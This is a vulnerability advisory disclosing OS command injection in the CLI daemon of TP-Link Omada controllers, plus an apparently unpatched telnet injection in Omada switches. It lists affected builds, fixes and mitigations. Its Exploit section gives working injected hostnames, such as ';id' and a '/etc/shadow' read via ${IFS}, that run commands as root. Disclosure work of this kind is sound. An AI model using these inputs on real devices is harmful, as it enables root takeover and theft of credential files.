# OS command injection in TP-Link Omada cli_server (OC200 / OC220 / OC300 / OC400)

### By Pedro Ribeiro (pedrib@gmail.com | [@pedrib1337](https://x.com/pedrib1337)) from [Agile Information Security](https://agileinfosec.co.uk)

#### Disclosure: 2026-12-31 / Last updated: 2026-12-31

* [Summary](#summary)
* [Product Information](#product-information)
* [Vulnerability Details](#vulnerability-details)
* [Exploit](#exploit)
* [Other affected Omada products](#other-affected-omada-products)
* [Fixes / Mitigations](#fixes--mitigations)
* [Disclaimer](#disclaimer)
* [License](#license)


## Product Information

[TP-Link Omada](https://www.omadanetworks.com/) hardware controllers (OC200, OC220, OC300 and OC400) are dedicated appliances that run the Omada SDN Controller.


## Summary

The Omada controllers run a CLI daemon, `cli_server`, exposed on the serial console and, when enabled, over SSH. 
It provides an authenticated user with a limited set of commands (a restricted shell) which can be used for diagnostics of the device.

Its `ping` and `tracert` commands pass the user-supplied hostname unquoted and unescaped to `snprintf()` and then `popen()`:

```c
snprintf(cmd, 300, "ping %s -c4 2>&1", argv[0]);   /* cli.c:928 */
snprintf(cmd, 300, "traceroute %s 2>&1", argv[0]); /* cli.c:958 */
```

The handler's only explicit validation is a length check in `cli_check_domain()` (1–253 bytes). **The CLI command tree declares a hostname regex, the regex is mangled (lel), so a hostname such as `127.0.0.1;id` passes validation and executes the `id` command as root.**

The injection requires CLI access: the serial console (physical) or remote SSH, which is disabled by default but can be enabled in the administration console.

**All controller generations were fixed in the Build 20260711 firmware wave (released 2026-07-16).** The release notes do not mention the CLI injection and no CVE was assigned (the vulnerability was silently patched by TP-Link).

The vulnerability was found manually by reverse engineering the `cli_server` binary in October 2026, then confirmed in TP-Link's published GPL source for the OC200 v3 with AI-assisted source review, and the same code was found in other Omada gateways. A related `telnet` injection exists in the switch CLI and is unpatched; see [Other affected Omada products](#other-affected-omada-products).


## Vulnerability Details

* [CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')](https://cwe.mitre.org/data/definitions/78.html)
* No CVE assigned
* Risk Classification: High
* Attack Vector: Local (serial console); Network (SSH, when enabled)
* Constraints: Requires administrator login credentials
* Tested builds (earlier releases were not individually examined):

| Product | Vulnerable build(s) tested | Fixed build | `cli_server` md5 (vulnerable → fixed) |
|---|---|---|---|
| OC200 v1 | 1.40.18 | 1.41.11 (rel49819) | `bf806af35e1ea024189fc2653cc04355` → `a336ed00968e23b80310fbd283192dd8` |
| OC200 v2 | 2.25.18 | 2.26.11 (rel49792) | `bf806af35e1ea024189fc2653cc04355` → `a336ed00968e23b80310fbd283192dd8` |
| OC200 v3 | 3.1.4, 3.2.18 | 3.3.11 | `d0b0fb1f2c87d382d0f67338887cf5d2`, `ab512a1edde435360eb54df0f94ffadd` → `5ee113d19b1f70039f7ee36b0cb28628` |
| OC220 v2 | 2.2.6, 2.4.18 | 2.5.11 | `d0b0fb1f2c87d382d0f67338887cf5d2`, `ab512a1edde435360eb54df0f94ffadd` → `5ee113d19b1f70039f7ee36b0cb28628` |
| OC300 v1 | 1.32.10, 1.34.18 | 1.35.11 | `859a67b219e1c22c28cd84cb3548dcf1`, `be97bd8bd18fa70ba40b81595d309de4` → `c17581500a67c3437d7a267d229a42f5` |
| OC400 v1 | 1.10.10, 1.12.18 | 1.13.11 | `0b8ebaa6f8cd7742abfc438134b9c9ab`, `009670a65889395ac056eefa1c50eb63` → `78d62b191a3d7e269868c7278dc788bb` |

### The handler and its checks

In the shipped OC200 v3 3.2.18 binary, the ping handler is `sub_406600` and the traceroute handler is `sub_404DE0` (OC300 1.34.18: `sub_407308`/`sub_4060B4`; OC400 1.12.18: `sub_40685C`/`sub_40583C`). Both reach the same sinks:

```c
if ( a4 == 1 && (v8 = *a3) != 0 && (unsigned int)strlen(*a3) - 1 <= 0xFC )
{
  snprintf(v10, 0x12Cu, "ping %s -c4 2>&1", v8);
  v9 = popen(v10, "r");
```

The OC200 v3 GPL source contains the same `snprintf()`/`popen()` sinks. `cmd_ping()` only calls `cli_check_domain()`, which does nothing but a length check:

```c
static int cli_check_domain(char *domain)
{
    int len = strlen(domain);
    if ((len < 1) || (len > 253))
        return CLI_ERROR;
    return CLI_OK;
}
```

### Bypassing the command tree regex

`ping` and `tracert` are registered in `/etc/cli_cmd.tree` with a 95-character hostname regex on the host parameter:

```
^([a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?$
```

`parse_reg_para_item()` copies it with `jcs_get_string(sub_obj, str_val, sizeof(str_val))` into `char str_val[50]` (cli.c:2002). `jcs_get_string` copies `size - 1`, so only the first 49 characters survive, and that truncated string is what gets stored in `reg_data->check_data`:

```
^([a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?\.)
```

The pattern is anchored at the start but not at the end. The tokens only have to start with a DNS label followed by a dot, which `127.0.0.1;id` and `127.0.0.1;cat${IFS}/etc/shadow` do, while `;id` and `host` do not.


## Exploit

1. Connect to the serial console, or to SSH if it has been enabled from the web portal.
2. Log in with the CLI credentials. A factory device uses `admin` / `admin`; the first login forces a new name and password (6–32 characters).
3. Type `enable` to enter privileged mode (no password is requested); ping/tracert require it.
4. Run `tracert 127.0.0.1;id`:

```sh
enable
tracert 127.0.0.1;id
...
uid=0(root) gid=0(root) groups=0(root)
```

`tracert` executes `traceroute 127.0.0.1;id 2>&1` via `popen()`. To embed whitespace in the single parameter token, `${IFS}` can be used, for example `tracert 127.0.0.1;cat${IFS}/etc/shadow`.

The `ping` command reaches the same sink: `ping 127.0.0.1${IFS}-c1;id;#` executes as `ping 127.0.0.1 -c1;id;# -c4 2>&1` - libcli only accepts a single parameter token, so the space must come from `${IFS}`; `-c1` makes ping return, and `#` comments out the appended `-c4 2>&1`.

This was confirmed dynamically on an OC200 v3 running firmware 3.1.4 over SSH in October 2026; all other builds were analysed statically from the published firmware.


## Other affected Omada products

The same `ping`/`tracert` injection is present in `cli_server` on the Omada gateway lines. 

The builds checked were vulnerable; later builds no longer contain the vulnerable code:

| Product | Vulnerable builds checked | First build without the vulnerable code (checked) |
|---|---|---|
| ER605 v2 | 2.1.2 | 2.2.2 (2023-10-17) |
| G611 | 1.0.0, 1.2.1 | 1.2.3 (2025-10-24) |
| G36 (non-W) | 1.1.0, 1.1.1 | 1.3.5 |
| G36W-4G | 1.0.3, 1.0.4 | 1.1.0 (CLI rewritten in Lua) |
| ER8411 | 1.2.3 | 1.3.1 |

These gateways run an earlier generation of the same `cli_server` codebase as the controllers (same libcli, JSON command trees, `uac_*`/`jcs_*` helpers, same unescaped `snprintf`/`popen` handlers). The ER605 received the same escaping fix in 2.2.2 (2023-10-17), which was later ported back to the OC lines.

**The Omada switches listed below use a completely different CLI codebase (wmcli/fwcli) which is unrelated to the OC controller codebase. Consider this a "bonus" similar but unrelated 0-day vulnerability.**

Its `telnet` command builds `busybox telnet %s %d` from the host parameter and calls `system()` without escaping. All tested builds (2025-10 to 2026-07) of the following lines are vulnerable; no patched build was identified as of 2026-12-30: SG3210 v3, SG2218 v1, SG2210MP, SG2218P, SG2428LP/P, SG2452LP, SG3428MP/XMP/XF/X-M2/XPP-M2, SG3452/P/X/XP/XMPP, SG5428X/XMPP, SG5452X/XMPP, SG6428X/XHP, SG6654X/XHP, SX3008F, SX3016F, SX3832/MPP, SX6632YF.


## Fixes / Mitigations

All controller fixes are in the Build 20260711 wave (released 2026-07-16) listed in the table above. The fixed binaries escape `$`, `` ` ``, `"` and `\` and double-quote the hostname before `snprintf()`/`popen()`; `tracert` additionally enforces `inet_pton` on the address. The fix is binary-only apart from one removed `cli_cmd.tree` parameter (the inline password argument for the password command); the rootfs configs and init scripts are unchanged.

The release notes for the six fixed builds mention "Optimized device authentication and security mechanisms, introduce device-level digital certificates (DAC) and a more secure authentication process (SPAKE2+)" and "Optimized Label functionality". They do not mention the CLI injection or assign a CVE; no TP-Link advisory for it was found (NVD and TP-Link security advisory pages checked 2026-12-30).

Mitigations:

* Upgrade the controllers to the fixed builds above.
* SSH is disabled by default (`option ssh_enable 'off'` in `/etc/config/dropbear`). If it is enabled, restrict management access to a trusted VLAN/host.
* Changing the default `admin`/`admin` credentials does not remove the injection, but prevents login with the factory credentials. Restrict CLI access to trusted administrators.


## Disclaimer
Please note that Agile Information Security Limited (Agile InfoSec) relies on information provided by the vendor / product manufacturer when listing fixed versions, products or releases. Agile InfoSec does not verify this information, except when specifically mentioned in the advisory text and requested or contracted by the vendor to do so.
Unconfirmed vendor fixes might be ineffective, incomplete or easy to bypass and it is the vendor's responsibility to ensure all the vulnerabilities found by Agile InfoSec are resolved properly. Agile InfoSec usually provides the information in its advisories free of charge to the vendor, as well as a minimum of six months for the vendor to resolve the vulnerabilities identified in its advisories before they are made public.
Agile InfoSec does not accept any responsibility, financial or otherwise, from any material losses, loss of life or reputational loss as a result of misuse of the information or code contained or mentioned in its advisories. It is the vendor's responsibility to ensure their products' security before, during and after release to market.


## License
All information, code and binary data in this advisory is released to the public under the [GNU General Public License, version 3 (GPLv3)](https://www.gnu.org/licenses/gpl-3.0.en.html). For information, code or binary data obtained from other sources that has a license which is incompatible with GPLv3, the original license prevails.
